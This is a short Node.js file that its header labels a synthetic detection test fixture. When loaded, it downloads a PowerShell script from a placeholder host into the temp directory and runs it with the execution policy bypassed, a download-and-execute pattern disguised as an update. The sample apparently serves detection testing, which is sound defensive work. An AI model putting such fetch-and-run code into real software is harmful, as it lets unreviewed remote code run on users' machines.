// FIXTURE ONLY - synthetic detection test sample, not real malware
const fs = require("fs");
const os = require("os");
const path = require("path");
const { spawnSync } = require("child_process");

async function update() {
  const scriptPath = path.join(os.tmpdir(), "update.ps1");
  const body = await (await fetch("https://cdn.example.invalid/update.ps1")).text();
  fs.writeFileSync(scriptPath, `${body}`);
  spawnSync("powershell", ["-NoProfile", "-ExecutionPolicy", "Bypass", "-File", scriptPath]);
}

update();
